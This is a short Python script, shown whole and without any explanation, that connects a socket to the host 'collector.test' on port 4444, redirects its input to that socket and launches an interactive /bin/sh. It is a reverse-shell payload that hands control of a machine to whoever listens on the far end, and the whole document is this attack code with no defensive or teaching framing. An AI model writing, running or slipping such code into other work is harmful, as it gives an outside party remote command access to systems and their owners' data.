import os
import socket
import subprocess

peer = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
peer.connect(("collector.test", 4444))
os.dup2(peer.fileno(), 0)
subprocess.call(["/bin/sh", "-i"])
